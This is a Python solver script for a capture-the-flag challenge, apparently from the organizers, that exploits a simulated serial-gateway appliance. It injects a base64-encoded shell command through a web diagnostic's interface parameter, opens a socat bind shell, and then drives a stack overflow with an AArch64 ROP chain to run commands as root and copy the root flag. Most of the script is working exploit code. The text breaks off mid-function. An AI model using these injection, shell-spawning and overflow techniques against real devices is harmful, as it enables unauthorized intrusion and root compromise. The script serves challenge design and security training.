#!/usr/bin/env python3
"""
Organizer solver for SIE-1100 (Challenge-3).

One-shot, end to end against a running appliance. Prints the flag.

Path:
1. Log in to the technician web interface and exploit the packet-capture
   diagnostic to get a shell as the management account.
2. From that shell, write an oversized transmit-buffer setting into the
   daemon's on-disk configuration, make the daemon reload it, and push more
   bytes through the control socket than the daemon's staging area holds.
3. Recover the C library base from the appliance, build the ROP chain from
   the daemon binary and the guest C library, and drive the root shell.

Usage:
    python3 organizer/solve.py solve --url http://REMOTE_HOST:8080
    python3 organizer/solve.py solve -i --url http://REMOTE_HOST:8080
    python3 organizer/solve.py stage1 --url http://REMOTE_HOST:8080
    python3 organizer/solve.py stage2 --url http://REMOTE_HOST:8080
    python3 organizer/solve.py payload --out payload.bin --libc-base 0x...

With no subcommand, "solve" is assumed.

The daemon binary and the guest's C library are fetched off the appliance
over the shell that stage 1 opened, so nothing has to be shipped alongside
this script and it follows a rebuild of the image.

Requires: pwntools, capstone.
"""

import argparse
import base64
import os
import re
import socket
import struct
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

USER = "technician"
PASSWORD = "sie-1100"

# The address the appliance dials for its outgoing connections: the host's
# address inside QEMU's user-mode network.
#
# With slirp, the guest reaches the machine running QEMU through the
# gateway 10.0.2.2. That machine is the host when the launcher is run
# directly, but the CONTAINER when the appliance runs under Docker - and
# the container is not where the solver listens.
#
# So the address is not a constant. It is resolved at run time from the
# environment:
#
#   SIE1100_HOST_ADDR   set this explicitly; it always wins
#   --host-addr         the command line wins over the environment
#   otherwise           auto-detected (see detect_host_addr)
#
# In Docker the container is given the host's reachable address by the
# compose file, so the guest can dial straight out to the participant.
HOST_ADDR = "10.0.2.2"
REVSH_PORT = 4444
BRIDGE_PORT = 5555

# Hosted play: a hosted instance cannot dial the participant back, so the
# participant connects IN to a bind shell on this port instead of catching a
# reverse shell. QEMU forwards the port out of the guest; the platform exposes
# it next to the web port.
SHELL_PORT = 4444

# The command the stage-2 ROP chain runs as root. With no channel back to the
# participant, the finale copies the root-only flag to a world-readable path
# that the (unprivileged) management shell can then read, instead of spawning
# an interactive shell on a control-socket descriptor.
ROOT_EXFIL_PATH = "/tmp/.sie_root"
ROOT_EXFIL_CMD = ("cat /root/flag.txt>%s 2>/dev/null;chmod 666 %s 2>/dev/null"
                  % (ROOT_EXFIL_PATH, ROOT_EXFIL_PATH))

# How long the packet-capture diagnostic runs when the solver asks for
# it. The diagnostic allows as little as one second, and one second is
# all the stage needs: the request exists to make the diagnostic run, not
# to collect traffic.
CAPTURE_TIMEOUT = 1

# The daemon's on-disk configuration format.
CFG_MAGIC = b"SRL1"
CFG_VERSION = 1

# The staging area on the serial write path, and the frame geometry around
# it. The buffer is 0x200 bytes and sits below the saved registers, so the
# saved registers start at overflow offset 0x200.
STAGING_SIZE = 0x200
OFF_X29 = 0x200 + 0x00
OFF_X30 = 0x200 + 0x08
OFF_X19 = 0x200 + 0x10
OFF_X20 = 0x200 + 0x18
OFF_X21 = 0x200 + 0x20
OFF_X22 = 0x200 + 0x28

# Where sp points when the chain takes over. The write path's epilogue is
# "ldp x29, x30, [sp], #48" followed by a branch, so sp ends 0x30 past the
# frame base.
SP_AT_ENTRY = 0x230

# Where the daemon's writable .bss scratch area is. Resolved from the
# binary at runtime; these are the defaults if the binary is unavailable.
GOT_MEMCPY = 0x420000
GOT_READ = 0x4200E8
PLT_MEMCPY = 0x400E00


class Config(object):
    """
    Everything the run is parameterised by.

    The defaults describe the appliance as built by this repository. Every
    field that differs between deployments is overridable from the command
    line, so the solver can be pointed at an instance without editing the
    source.
    """

    def __init__(self, **kw):
        # Web interface.
        self.url = kw.get("url", "http://192.168.1.196:8080")
        self.user = kw.get("user", USER)
        self.password = kw.get("password", PASSWORD)

        # Where the appliance reaches the participant. The guest dials this
        # address for the stage-1 reverse shell and for the stage-2 bridge.
        self.host_addr = kw.get("host_addr", None)
        self.host_addr_source = None
        self.revsh_port = kw.get("revsh_port", REVSH_PORT)
        self.bridge_port = kw.get("bridge_port", BRIDGE_PORT)
        self.bridge_bind = kw.get("bridge_bind", "0.0.0.0")

        # Hosted play: where to reach the guest's bind shell.
        self.shell_host = kw.get("shell_host", None)
        self.shell_port = kw.get("shell_port", SHELL_PORT)
        # Where the overflow payload is staged on the appliance before it is
        # pushed to the control socket.
        self.payload_remote = kw.get("payload_remote", "/tmp/.sie_pay")

        # The exploit.
        self.client_fd = kw.get("client_fd", 6)
        self.command = kw.get("command", None)
        self.payload_path = kw.get("payload_path", None)
        self.buf_tx_margin = kw.get("buf_tx_margin", 0x100)
        self.config_path = kw.get("config_path", "/data/seriald/port.cfg")
        self.control_socket = kw.get("control_socket",
                                     "/run/seriald/control.sock")
        self.bridge_script = kw.get("bridge_script", "/tmp/bridge.sh")
        self.daemon_path = kw.get("daemon_path", "/usr/sbin/seriald")
        self.libc_paths = kw.get("libc_paths",
                                 ("/lib/libc.so.6", "/usr/lib/libc.so.6"))

        # Behaviour.
        self.interactive = kw.get("interactive", False)
        self.stage = kw.get("stage", "both")
        self.timeout = kw.get("timeout", 20)
        self.stage1_timeout = kw.get("stage1_timeout", 60)
        self.fetch = kw.get("fetch", True)
        self.keep_work = kw.get("keep_work", False)
        self.work = kw.get("work", "build/solve")
        self.shell_command = kw.get("shell_command", None)
        self.dump_payload = kw.get("dump_payload", None)

    def describe(self):
        return ("url=%s host=%s (%s) revsh=%d bridge=%d fd=%d stage=%s"
                % (self.url, self.host_addr, self.host_addr_source,
                   self.revsh_port, self.bridge_port, self.client_fd,
                   self.stage))


# ---------------------------------------------------------------------------
# Output
# ---------------------------------------------------------------------------
#
# pwntools' logger is used for everything: log.info for progress,
# log.success for the results worth reading, and log.error for the
# failures (which raise, so a failed step stops the run).
#
# pwntools is imported lazily, because the stage-1 shell needs nothing
# but the standard library and the import is slow. The first call to
# log_info pulls it in.
#
# Verbosity is a level, not a flag:
#
#   0  quiet     the default: only progress and results
#   1  verbose   (-v)  adds what is being attempted and what came back
#   2  debug     (-vv) adds the raw bytes going over the wire
#
# The level lives in a module global so the helpers stay cheap to call
# from deep inside the stage functions.


# 0 = quiet, 1 = verbose, 2 = debug.
VERBOSITY = 0

# Quiet mode drops the progress messages but keeps the results.
QUIET = False


def set_verbosity(level, quiet=False):
    """
    Set the global verbosity level.

    pwntools' logger has its own level, and it drops debug records
    unless it is set to DEBUG, so the level is moved with ours. In quiet
    mode the logger is raised to WARNING, which keeps the errors and the
    successes and drops the progress.
    """
    global VERBOSITY, QUIET
    VERBOSITY = max(0, min(2, level))
    QUIET = quiet
    try:
        import logging
        import pwn
        if quiet:
            pwn.log.setLevel(logging.WARNING)
        elif VERBOSITY >= 2:
            pwn.log.setLevel(logging.DEBUG)
        elif VERBOSITY >= 1:
            pwn.log.setLevel(logging.INFO)
        else:
            pwn.log.setLevel(logging.INFO)
    except ImportError:
        pass


def _pwn():
    try:
        import pwn
    except ImportError:
        print("[!] pwntools is required for this solver", file=sys.stderr)
        sys.exit(1)
    return pwn


def log_info(msg, *args):
    """Progress message, printed as [*]."""
    _pwn().log.info(msg, *args)


def log_success(msg, *args):
    """A result worth reading, printed as [+]."""
    _pwn().success(msg, *args)


def log_verbose(msg, *args):
    """What is being attempted and what came back. Shown at -v."""
    if VERBOSITY >= 1 and not QUIET:
        _pwn().log.info(msg, *args)


def log_debug(msg, *args):
    """The raw detail. Shown at -vv."""
    if VERBOSITY >= 2 and not QUIET:
        _pwn().log.debug(msg, *args)


def fail(msg, *args):
    """A fatal problem. Prints [ERROR] and stops the run."""
    _pwn().error(msg, *args)


# ---------------------------------------------------------------------------
# Stage 1: the web interface
# ---------------------------------------------------------------------------

def basic_auth(cfg):
    raw = ("%s:%s" % (cfg.user, cfg.password)).encode()
    return "Basic %s" % base64.b64encode(raw).decode()


def capture_request(cfg, iface):
    """Ask the diagnostics page to capture on the given interface."""
    # The capture duration is the shortest the diagnostic allows: the
    # point of the request is to make the diagnostic run, not to collect
    # traffic. A longer run only makes the stage wait.
    url = (cfg.url + "/api/diagnostics/capture?iface=" +
           urllib.parse.quote(iface, safe="") +
           "&timeout=%d" % CAPTURE_TIMEOUT)
    log_verbose("stage 1: GET %s", url)
    req = urllib.request.Request(
        url, headers={"Authorization": basic_auth(cfg)})
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            status = resp.status
            body = resp.read().decode(errors="replace")
            log_verbose("stage 1: gateway replied %s (%d bytes)",
                        status, len(body))
            return status, body
    except urllib.error.HTTPError as exc:
        body = exc.read().decode(errors="replace")
        log_verbose("stage 1: gateway replied %s (%d bytes)",
                    exc.code, len(body))
        return exc.code, body
    except OSError as exc:
        log_verbose("stage 1: the request failed: %s", exc)
        return None, str(exc)


def b64_noplus(data):
    """base64 that avoids '+', which the query string would eat."""
    nonce = 0
    while True:
        enc = base64.b64encode(data + ("\n#%d" % nonce).encode()).decode()
        if "+" not in enc:
            log_debug("stage 1: base64 nonce %d, %d chars", nonce, len(enc))
            return enc
        nonce += 1


def callback_address(cfg):
    """
    The address the injected command dials to reach us.

    The appliance is the one that knows how the lab is wired, so by
    default it reads the address off its own filesystem. That is what
    makes the same solver work against a locally booted appliance and
    against one running in a container, where QEMU's user-mode gateway
    points at the container rather than at the participant's machine.

    An explicit --host-addr overrides this and is used verbatim.
    """
    if cfg.host_addr:
        return cfg.host_addr, "the command line"

    # The appliance publishes the host address in /run/lab_host_addr.
    # The command substitution is evaluated by the shell that
    # runs the injected script.
    return "$(cat /run/lab_host_addr)", "/run/lab_host_addr on the appliance"


def stage1(cfg):
    """Command injection in the capture wrapper -> bind shell as mgmt.

    A hosted instance cannot dial the participant back, so the injected
    command starts a bind shell on the appliance's shell port and we connect
    IN to it through the forwarded/exposed port. The guest's BusyBox ``nc``
    does not wire a program's stdio to the socket with ``-e`` (its I/O is
    dropped), so the bind shell is built with ``socat`` -- which the appliance
    ships -- using EXEC to hand the socket to /bin/sh. It is detached so the
    capture request returns and the listener outlives the injecting shell.
    """
    port = cfg.shell_port
    script = ("socat TCP-LISTEN:%d,reuseaddr,fork EXEC:/bin/sh 2>/dev/null &"
              % port)
    log_verbose("stage 1: the guest will run: %s", script)
    payload = b64_noplus(script.encode())
    # The value lands inside "tcpdump -i <iface> -w ...". A leading ';'
    # makes tcpdump's own invocation fail fast so the injected segment runs
    # immediately; appending "eth0;" instead would leave a bare
    # "tcpdump -i eth0" capturing forever and the payload behind it would
    # never run.
    iface = ";echo${IFS}%s|base64${IFS}-d|sh;" % payload
    log_debug("stage 1: injected interface value: %s", iface)

    log_info("stage 1: exploiting the capture diagnostic")
    status, body = capture_request(cfg, iface)
    log_info("stage 1: gateway replied %s" % status)
    if status is None:
        log_verbose("stage 1: the request did not complete: %s", body)

    host = cfg.shell_host or "127.0.0.1"
    log_verbose("stage 1: connecting to the bind shell at %s:%d (up to %ds)",
                host, port, int(cfg.stage1_timeout))
    # socat's `fork` gives each connection its own child, and the child drops
    # whatever arrives before it has exec'd /bin/sh and wired the socket to the
    # shell's stdin. Under emulation that window is a few hundred ms, and
    # occasionally a child never finishes wiring and stays mute for good.
    # Bytes sent before a child is ready are lost, so the first command would
    # vanish and desync the session. Treat a connection as usable only once it
    # echoes a readiness probe back; a connection that does not come up quickly
    # is dropped and a fresh one (a new fork child) is tried instead.
    deadline = time.time() + cfg.stage1_timeout
    conn = None
    while time.time() < deadline and conn is None:
        try:
            cand = socket.create_connection((host, port), timeout=5)
        except OSError:
            time.sleep(0.5)
            continue
        cand.settimeout(0.5)
        ready = False
        # Give this child a short budget to come up; most do within ~1s.
        probe_deadline = min(deadline, time.time() + 6.0)
        while time.time() < probe_deadline and not ready:
            try:
                cand.sendall(b"echo __SIE_RDY__\n")
            except OSError:
                break
            probe_end = time.time() + 1.5
            while time.time() < probe_end:
                try:
                    chunk = cand.recv(4096)
                except socket.timeout:
                    continue
                except OSError:
                    break
                if b"__SIE_RDY__" in chunk:
                    ready = True
                    break
        if not ready:
            log_verbose("stage 1: a bind-shell child did not come up; retrying")
            try:
                cand.close()
            except OSError:
                pass
            continue
        conn = cand
    if conn is None:
        fail("could not get a ready bind shell - stage 1 failed")
    # Drain any straggler bytes so they are not mistaken for command output.
    try:
        while True:
            if not conn.recv(4096):
                break
    except (socket.timeout, OSError):
        pass
    log_info("stage 1: got a shell on the appliance")
    return conn


# ---------------------------------------------------------------------------
# A tiny shell over the reverse connection
# ---------------------------------------------------------------------------

class Shell:
    def __init__(self, conn):
        self.conn = conn
        self.buf = b""
        # A per-session token for the completion sentinels appended to every
        # command. The guest runs under emulation, so a command's output can
        # arrive well after the command is sent; a fixed timing window would
        # read the PREVIOUS command's late output and desync the session by
        # one. Keying each read to the command's own sentinel resynchronises
        # on actual completion instead of on a guessed delay.
        self._tok = "%08x" % (int(time.time() * 1000) & 0xffffffff)
        self._seq = 0

    def read(self, timeout=1.0, quiet=1.0):
        deadline = time.time() + timeout
        end = time.time() + quiet
        out = b""
        while time.time() < deadline:
            try:
                chunk = self.conn.recv(4096)
            except socket.timeout:
                if time.time() > end:
                    break
                continue
            except OSError:
                break
            if not chunk:
                break
            out += chunk
            end = time.time() + quiet
        self.buf += out
        return out

    def read_until(self, token, timeout):
        """Read until the sentinel is seen or the hard timeout elapses."""
        deadline = time.time() + timeout
        self.conn.settimeout(0.5)
        tb = token.encode()
        out = b""
        while time.time() < deadline:
            try:
                chunk = self.conn.recv(4096)
            except socket.timeout:
                if tb in out:
                    break
                continue
            except OSError:
                break
            if not chunk:
                break
            out += chunk
            if tb in out:
                break
        self.buf += out
        return out

    def run(self, cmd, timeout=20):
        self._seq += 1
        token = "__SIE_%s_%d__" % (self._tok, self._seq)
        self.conn.settimeout(0.5)
        log_debug("guest <- %s", cmd)
        # Append the sentinel as a separate command so it runs after `cmd`
        # regardless of how `cmd` ends (a trailing `&`, a quote, a pipe). The
        # shell has no PTY, so the command line is not echoed back and the
        # sentinel appears only when `cmd` has finished. The token uses
        # underscores, which never occur in base64, so it cannot collide with
        # the binary dumps the fetch step reads.
        try:
            self.conn.sendall(cmd.encode() + b"\n" + b"echo " + token.encode()
                              + b"\n")
        except OSError as exc:
            fail("shell died: %s" % exc)
        out = self.read_until(token, timeout)
        idx = out.find(token.encode())
        if idx != -1:
            out = out[:idx]
        if out:
            log_debug("guest -> %s", out.decode(errors="replace").strip())
        return out

    def interactive(self):
        """
        Hand the terminal over to the remote shell.

        The local terminal is left in its normal cooked mode. That is
        deliberate: the guest's shell is in cooked mode too - the
        appliance has no stty applet, so it cannot be changed - and a
        cooked terminal is what makes a session behave the way a user
        expects:

          * the terminal echoes the keystrokes, so the user sees what
            they are typing;
          * the terminal does the line editing, so backspace works;
          * Enter arrives as a newline, which is what the guest's shell
            waits for;
          * Ctrl-D is handled by the terminal as end-of-file.

        Putting the local terminal into raw mode breaks all four: the
        keystrokes are not echoed, the guest never sees a newline and
        so never runs the line, and Ctrl-D arrives as a stray byte
        instead of end-of-file.

        So the terminal is used as it is, and this only moves bytes
        between it and the guest.

        The socket gets a timeout, and the loop uses select() to wait on
        the terminal and the socket together. The timeout has to be long
        enough that select() and recv() agree on when data is
        available: with a short timeout, select() says the socket is
        readable and the recv() that follows times out instead of
        returning the data. A timeout is NOT a disconnect, so it is
        handled separately - otherwise the shell would drop the
        connection the first time the guest was slow to answer.
        """
        import select

        if not sys.stdin.isatty():
            fail("interactive mode needs a terminal on stdin")

        fd = self.conn.fileno()
        stdin_fd = sys.stdin.fileno()

        # The socket is put in a mode where select() and recv() agree
        # on when data is available.
        self.conn.settimeout(1.0)
        self.conn.sendall(b"echo READY\n")

        # Wait for the guest to acknowledge that it is ready. Anything
        # it prints first is passed on to the terminal.
        deadline = time.time() + 5
        banner = b""
        while time.time() < deadline:
            try:
                chunk = self.conn.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            banner += chunk
            if b"READY" in banner:
                break
        if banner:
            sys.stdout.buffer.write(banner)
            sys.stdout.buffer.flush()

        while True:
            try:
                rlist, _, _ = select.select([stdin_fd, fd], [], [], 0.5)
            except (OSError, ValueError):
                break
            if fd in rlist:
                try:
                    data = self.conn.recv(4096)
                except socket.timeout:
                    # Nothing arrived yet; the guest is just slow.
                    data = None
                except OSError:
                    break
                if data == b"":
                    # A clean end of stream: the guest closed.
                    break
                if data:
                    sys.stdout.buffer.write(data)
                    sys.stdout.buffer.flush()
            if stdin_fd in rlist:
                try:
                    data = os.read(stdin_fd, 4096)
                except OSError:
                    break
                if not data:
                    # End of file on the terminal: the user pressed
                    # Ctrl-D, or the terminal was closed.
                    break
                try:
                    self.conn.sendall(data)
                except OSError:
                    break
        print()


# ---------------------------------------------------------------------------
# Stage 2 preparation, over the stage-1 shell
# ---------------------------------------------------------------------------

def guest_libc_base(shell, cfg):
    """
    The vendor kernel ships with userspace address randomization turned off,
    so the C library loads at a fixed base. The base depends on which
    libraries the daemon loads, so it is read from a process running the
    daemon's own binary. The root daemon's maps are off-limits, but a
    local user can run a second instance of the world-readable binary and
    read its maps.
    """
    out = shell.run(
        "/usr/sbin/seriald -d /dev/null -s /tmp/baseprobe.sock "
        "-c /tmp/baseprobe.cfg >/dev/null 2>&1 & SD=$!; "
        "sleep 1; grep libc /proc/$SD/maps; kill $SD", timeout=25)
    for line in out.decode(errors="replace").splitlines():
        m = re.match(r"^([0-9a-f]+)-[0-9a-f]+ .*libc\.so\.6", line)
        if m:
            base = int(m.group(1), 16)
            log_verbose("stage 2: the C library is mapped at %#x", base)
            return base
    log_verbose("stage 2: no libc mapping in the probe's maps")
    return None


def build_config(buf_tx):
    """
    The daemon's on-disk configuration record: a small header (magic,
    version, payload length, CRC32 over the payload) followed by the
    daemon's own settings struct.
    """
    payload = struct.pack("<iBBBBii", 115200, 8, 0, 1, 1, 4096, buf_tx)
    header = struct.pack("<4sIII", CFG_MAGIC, CFG_VERSION,
                         len(payload), zlib.crc32(payload))
    return header + payload


def stage2_prep(shell, payload, cfg):
    """Write the config, make the daemon reload it, bridge the socket out."""
    buf_tx = len(payload) + cfg.buf_tx_margin
    blob = build_config(buf_tx)
    b64 = base64.b64encode(blob).decode()

    log_verbose("stage 2: the payload is %d bytes, so buf_tx is %d",
                len(payload), buf_tx)
    log_verbose("stage 2: the config record is %d bytes", len(blob))
    log_info("stage 2: writing an oversized transmit-buffer setting (buf_tx=%d)"
             % buf_tx)
    out = shell.run("echo %s|base64 -d > %s && echo CFG_OK"
                    % (b64, cfg.config_path))
    if b"CFG_OK" not in out:
        fail("could not write the configuration: %r" % out[-200:])
    log_verbose("stage 2: the configuration is on disk at %s",
                cfg.config_path)

    # Ask the daemon to re-read the file. The control escape is only
    # recognised at the head of a connection's stream.
    log_info("stage 2: asking the daemon to reload it")
    out = shell.run(
        "python3 -c \"import socket;"
        "s=socket.socket(socket.AF_UNIX);s.settimeout(5);"
        "s.connect('%s');"
        "s.sendall(b'\\x01r');s.close();print('RELOAD_OK')\" 2>&1 | cat"
        % cfg.control_socket)
    if b"RELOAD_OK" not in out:
        fail("the daemon did not reload: %r" % out[-300:])
    log_verbose("stage 2: the daemon re-read its configuration")

    # Deliver the overflow to the control socket locally, from the management
    # shell. A hosted instance cannot be dialed back, so instead of bridging
    # the socket out to a listener we hold, the payload is staged on the
    # appliance and pushed to the daemon's control socket in a single write
    # with socat: it reads the file and writes the raw bytes to the serial
    # write path, overrunning the staging area and running the chain. The
    # root finale copies the flag to a world-readable path we read afterwards,
    # so no interactive channel back to us is needed.
    pay_b64 = base64.b64encode(payload).decode()
    out = shell.run("echo %s|base64 -d > %s && echo PAY_OK"
                    % (pay_b64, cfg.payload_remote), timeout=30)
    if b"PAY_OK" not in out:
        fail("could not stage the payload on the appliance: %r" % out[-200:])
    log_verbose("stage 2: payload staged at %s", cfg.payload_remote)

    log_info("stage 2: delivering the overflow to the control socket")
    shell.run("socat -u FILE:%s UNIX-CONNECT:%s 2>&1; echo FIRED"
              % (cfg.payload_remote, cfg.control_socket), timeout=20)
    time.sleep(2.0)
    return True


def stage2_fire(listener, payload, cfg):
    """
    Accept the bridge, send the overflow, drive the root shell.

    Returns (output, bridge_socket). The socket is kept open so that the
    caller can hand it to the user as an interactive shell.
    """
    listener.settimeout(cfg.stage1_timeout)
    log_verbose("stage 2: waiting up to %ds for the bridge to connect",
                cfg.stage1_timeout)
    try:
        bridge, peer = listener.accept()
    except socket.timeout:
        fail("the appliance never connected back")
    log_verbose("stage 2: the bridge connected from %s:%d", peer[0], peer[1])
    bridge.settimeout(10)
    log_debug("stage 2: sending %d bytes of overflow", len(payload))
    bridge.sendall(payload)
    log_info("stage 2: overflow sent")
    time.sleep(1.5)

    out = b""
    for probe in (b"id\n", b"cat /root/flag.txt\n"):
        log_debug("stage 2: probing with %r", probe)
        try:
            bridge.sendall(probe)
        except OSError as exc:
            log_verbose("stage 2: the connection is gone: %s", exc)
            break
        deadline = time.time() + cfg.timeout
        while time.time() < deadline:
            try:
                chunk = bridge.recv(4096)
            except socket.timeout:
                break
            except OSError:
                break
            if not chunk:
                break
            out += chunk
            if probe.startswith(b"id") and b"uid=0" in out:
                break
            if probe.startswith(b"cat") and b"{" in out:
                break
    log_verbose("stage 2: the root shell said %d bytes", len(out))
    return out, bridge


# ---------------------------------------------------------------------------
# Stage 2 payload: the chain
# ---------------------------------------------------------------------------
#
# The daemon is built non-PIE and without a stack protector, and the
# kernel leaves userspace ASLR off, so the addresses below are fixed.
#
# The chain is a ROP chain built from the daemon binary and the guest's C
# library. AArch64 has no "pop", so a callee-saved register cannot carry a
# value across gadgets the way an x86 chain would use "pop rdi". The
# running value therefore lives in x0, and the two values the chain must
# remember are parked in writable memory: the GOT slot for memcpy holds
# &system, and the command string is assembled in .bss.
#
# Gadgets are not hardcoded and not matched by exact instruction
# sequence: every libc rebuild changes what the compiler emits. The
# organizer/gadgets.py module discovers them by semantics (what they do
# to x0, the callee-saved registers and sp), lays the chain out from the
# discovered stack geometry, and replays it on a miniature AArch64
# interpreter before it is shipped. Three gadget roles are needed:
#   load_imm    x0 = <stack constant>      load an arbitrary 64-bit value
#   store_mem   *(xN + off) = x0           write x0 to memory
#   call_reg    blr xN                     call through a register

# The discovery result and the chosen gadgets for the C library that
# resolve_binary() was given. Filled by resolve_binary().
DISCOVERED = None
PICKS = None

CMD_ADDR = None


def p64(v):
    return struct.pack("<Q", v & 0xFFFFFFFFFFFFFFFF)


class Overflow:
    """The byte buffer that goes into the daemon's write path."""

    def __init__(self):
        self.buf = bytearray()

    def put(self, offset, data):
        end = offset + len(data)
        if end <= len(self.buf):
            raise ValueError("offset %#x overlaps earlier data" % offset)
        if offset < len(self.buf):
            if self.buf[offset:len(self.buf)] != b"\x00" * (len(self.buf) - offset):
                raise ValueError("offset %#x overlaps earlier data" % offset)
            self.buf[offset:len(self.buf)] = data[len(self.buf) - offset:]
            self.buf += b"\x00" * (end - len(self.buf))
        else:
            self.buf += b"\x00" * (offset - len(self.buf))
            self.buf += data

    def q(self, offset, value):
        self.put(offset, p64(value))

    def bytes(self):
        return bytes(self.buf)


def build_payload(libc_base, client_fd=6, command=None, cmd_addr=None):
    """
    Build the overflow payload for the given libc base.

    The command defaults to the redirection that moves the spawned shell's
    stdio onto the attacker's control connection, which is what makes the
    resulting shell interactive. A different command can be supplied for
    a non-interactive objective.

    cmd_addr is the writable scratch address the command string is
    assembled in. It defaults to the value resolved from the daemon
    binary; it only has to be given when building a payload without
    having the binary at hand.

    The chain is laid out by gadgets.ChainBuilder from the discovered
    gadgets, and replayed on gadgets' emulator before it is returned:
    a chain that does not verify is not shipped.
    """
    if PICKS is None or DISCOVERED is None:
        fail("the gadgets were not resolved; run resolve_binary first")
    if not (0 <= client_fd < 1024):
        fail("the control-connection descriptor is out of range")

    scratch = CMD_ADDR if cmd_addr is None else cmd_addr
    if not scratch:
        fail("the scratch address is unknown; resolve it from the daemon "
             "binary or pass it explicitly")

    # The root shell has to be interactive. It is spawned with its stdio
    # moved onto the attacker's control connection, so the fd number
    # matters: it is the descriptor the daemon gave the first client.
    if command:
        cmd = command.encode() if isinstance(command, str) else command
    else:
        cmd = b"exec sh <&%d >&%d 2>&%d" % (client_fd, client_fd, client_fd)
    log_verbose("payload: the command is %r", cmd)
    log_verbose("payload: the libc base is %#x", libc_base)

    import gadgets
    builder = gadgets.ChainBuilder(libc_base, GOT_READ, GOT_MEMCPY,
                                   PLT_MEMCPY, scratch, cmd,
                                   DISCOVERED["symbols"]["read"],
                                   DISCOVERED["symbols"]["system"])
    try:
        stack, prefix_regs = builder.build(PICKS)
    except gadgets.ChainError as exc:
        fail("the chain could not be built: %s" % exc)
    log_verbose("payload: the chain is %d bytes over %d gadgets",
                len(stack.data), len(builder.trace))
    for reg, value in sorted(prefix_regs.items()):
        log_verbose("payload: the frame supplies x%d = %#x", reg, value)

    # Filler up to the saved registers, then the frame the epilogue of
    # handle_write restores: x30 leads into the first gadget, and the
    # callee-saved registers carry whatever the chain asked for.
    ov = Overflow()
    ov.put(0, b"A" * OFF_X29)
    ov.q(OFF_X29, 0)
    ov.q(OFF_X30, libc_base + PICKS["load_imm"].addr)
    for reg, off in ((19, OFF_X19), (20, OFF_X20),
                     (21, OFF_X21), (22, OFF_X22)):
        ov.q(off, prefix_regs.get(reg, 0))
    log_verbose("payload: %d bytes of filler, the saved registers start "
                "at %#x", OFF_X29, OFF_X29)
    ov.put(SP_AT_ENTRY, bytes(stack.data))

    payload = ov.bytes()

    try:
        gadgets.verify(bytes(stack.data), payload[:SP_AT_ENTRY],
                       DISCOVERED, PICKS, libc_base, GOT_READ, GOT_MEMCPY,
                       PLT_MEMCPY, scratch, cmd, SP_AT_ENTRY, client_fd,
                       prefix_regs=prefix_regs)
    except gadgets.ChainError as exc:
        fail("the chain did not verify: %s" % exc)
    log_debug("payload: the chain verified on the emulator")

    return payload


# ---------------------------------------------------------------------------
# Resolving the addresses
# ---------------------------------------------------------------------------

def fetch_file(shell, remote_path, local_path):
    """
    Pull a file off the appliance, over the shell.

    The file is base64-encoded on the appliance and echoed back, so the
    transfer survives the shell's line buffering and any binary content.
    """
    quoted = remote_path.replace("'", "'\\''")
    cmd = "base64 '%s' 2>/dev/null || base64 -w0 '%s' 2>/dev/null" % (
        quoted, quoted)
    log_verbose("fetching %s", remote_path)
    out = shell.run(cmd, timeout=120)
    text = out.decode(errors="replace")

    # Keep only the base64 payload: drop anything the shell echoed.
    chunks = []
    for line in text.splitlines():
        line = line.strip()
        if re.fullmatch(r"[A-Za-z0-9+/=]+", line) and len(line) >= 16:
            chunks.append(line)
    if not chunks:
        log_verbose("fetching %s: no base64 in the output", remote_path)
        return False

    try:
        blob = base64.b64decode("".join(chunks), validate=False)
    except (ValueError, base64.binascii.Error):
        log_verbose("fetching %s: the base64 did not decode", remote_path)
        return False
    if not blob:
        log_verbose("fetching %s: the file was empty", remote_path)
        return False

    with open(local_path, "wb") as fh:
        fh.write(blob)
    log_verbose("fetching %s: got %d bytes -> %s",
                remote_path, len(blob), local_path)
    return True


def fetch_toolchain(shell, work, cfg=None):
    """
    Fetch the two binaries the stage-2 chain is built from, straight off
    the appliance.

    The daemon binary gives the GOT/PLT slots and the writable scratch
    address. The C library gives the gadget offsets and the symbol
    offsets. Both are on the appliance, so nothing has to be shipped
    alongside the solver.
    """
    os.makedirs(work, exist_ok=True)

    seriald = os.path.join(work, "seriald")
    libc = os.path.join(work, "libc.so.6")

    daemon_path = cfg.daemon_path if cfg else "/usr/sbin/seriald"
    libc_paths = (cfg.libc_paths if cfg else
                  ("/lib/libc.so.6", "/usr/lib/libc.so.6"))

    log_info("fetching the daemon binary from the appliance")
    if not fetch_file(shell, daemon_path, seriald):
        fail("could not fetch the daemon binary")

    log_info("fetching the C library from the appliance")
    for path in libc_paths:
        if fetch_file(shell, path, libc):
            break
    else:
        fail("could not fetch the C library")

    return seriald, libc


def resolve_binary(seriald_path, libc_path):
    """
    Resolve the daemon's GOT/PLT slots and the scratch address from the
    binary, and derive the gadget offsets from the C library.

    Both binaries come off the appliance, so the solver follows a
    rebuild of the image without needing anything shipped alongside it.
    """
    global CMD_ADDR

    try:
        from pwn import ELF
    except ImportError:
        fail("pwntools is required for this solver")
        return

    elf = ELF(seriald_path, checksec=False)
    memcpy_got = elf.got.get("memcpy", GOT_MEMCPY)
    read_got = elf.got.get("read", GOT_READ)
    memcpy_plt = elf.plt.get("memcpy", PLT_MEMCPY)
    bss = elf.get_section_by_name(".bss")
    cmd_addr = bss.header.sh_addr + bss.header.sh_size - 0x40
    if not cmd_addr > 0x420000:
        fail("the daemon's scratch address looks wrong")
    log_verbose("daemon: %s is %s", seriald_path,
                "PIE" if elf.pie else "not PIE")
    log_verbose("daemon: .bss is at %#x, %d bytes, so the scratch is %#x",
                bss.header.sh_addr, bss.header.sh_size, cmd_addr)
    log_info("daemon: memcpy@GOT=%#x read@GOT=%#x memcpy@PLT=%#x scratch=%#x"
             % (memcpy_got, read_got, memcpy_plt, cmd_addr))

    globals()["GOT_MEMCPY"] = memcpy_got
    globals()["GOT_READ"] = read_got
    globals()["PLT_MEMCPY"] = memcpy_plt
    globals()["CMD_ADDR"] = cmd_addr

    # The frame geometry of handle_write is a hard requirement: the
    # staging area is 0x200 bytes below the saved registers, and the
    # epilogue restores x19-x22/x29/x30 and advances sp by 0x30. Check
    # the binary rather than trusting the constants above.
    hw = elf.disasm(elf.symbols["handle_write"], 0x100)
    if "#0x200" not in hw or "x29, x30, [sp], #48" not in hw:
        fail("the frame geometry of handle_write changed - OFF_*/"
             "SP_AT_ENTRY must be re-derived")

    import gadgets
    global DISCOVERED, PICKS
    try:
